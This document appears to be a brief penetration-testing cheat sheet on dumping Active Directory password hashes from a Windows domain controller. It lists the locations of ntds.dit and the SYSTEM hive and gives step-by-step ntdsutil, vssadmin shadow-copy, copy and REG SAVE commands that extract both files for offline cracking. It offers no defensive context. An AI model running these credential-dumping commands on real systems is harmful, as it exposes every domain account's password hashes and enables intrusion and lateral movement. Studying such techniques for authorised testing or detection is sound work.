# Dumping Domain Hashes 

- Stored on disk in NTLM 
- Older versions of windows may also store using LM
- C:\Windows\NTDS\ntds.dit
- C:\windows\system32\config\SYSTEM

## NTDSUTIL

- Microsoft built in tool
- Automatically finds the files, takes a volume shadow copy

`C:\> ntdsutil`

```
C:\> ntdsutil
activate instanse ntds
ifm
create full c:\audit
quit
quit
```



- Creates a folder C:\audit containing the ntds.dit and SYSTEM file 

## VSSAdmin

- Create a Volume shadow copy

`vssadmin create shadow /for=C:`

- Extract NTDS.dit from VSC

`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds.dit C:\audit\ntds.dit`

- Copy SYSTEM file 

`REG SAVE HKLM\SYSTEM C:\audit\SYSTEM`

`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\SYSTEM C:\audit\SYSTEM`

